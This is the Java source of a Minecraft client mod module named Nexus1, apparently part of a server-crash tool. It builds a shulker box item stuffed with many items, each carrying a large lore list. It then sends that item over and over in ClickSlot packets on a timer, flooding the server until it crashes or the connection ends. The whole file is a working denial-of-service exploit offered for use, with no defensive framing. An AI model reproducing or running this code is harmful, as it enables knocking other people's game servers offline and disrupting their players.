package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger; // Added

public class Nexus1 {
    private static ScheduledExecutorService ex;
    public static void send(int packets, int size, int scales, int sleep, long loops) {
        if (ex != null && !ex.isShutdown()) ex.shutdownNow();
        NbtCompound loreTag = new NbtCompound(); NbtList loreList = new NbtList();
        for (int i = 0; i < size; i++) loreList.add(new NbtCompound());
        loreTag.put("Lore", loreList);
        NbtCompound shulkerTag = new NbtCompound(); NbtList itemsList = new NbtList();
        for (int i = 0; i < scales; i++) {
            NbtCompound item = new NbtCompound();
            item.putByte("Slot", (byte) i); item.putString("id", "minecraft:stone");
            item.putByte("Count", (byte) 1); item.put("tag", loreTag); itemsList.add(item);
        }
        shulkerTag.put("Items", itemsList);
        ItemStack stack = new ItemStack(Items.SHULKER_BOX);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(shulkerTag));
        AtomicInteger check = new AtomicInteger(0);
        ex = Executors.newSingleThreadScheduledExecutor();
        ex.scheduleWithFixedDelay(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 37, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check.getAndIncrement();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}